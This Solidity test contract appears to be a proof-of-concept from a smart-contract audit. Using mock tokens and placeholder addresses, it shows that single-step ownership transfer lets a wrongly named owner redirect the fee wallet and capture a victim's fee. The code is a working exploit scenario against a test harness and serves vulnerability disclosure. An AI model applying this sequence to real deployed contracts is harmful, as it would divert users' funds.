// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L01_r1 is ExhibitHarness {
    address constant LEGIT_FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant ATTACKER = address(0xBAD);
    address constant VICTIM = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);

        // Attacker is now owner: redirect fee collection wallet to self
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Victim creates agent; fee now flows to attacker instead of legit wallet
        bytes32 pid = keccak256("victim-project");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture fee");
    }
}
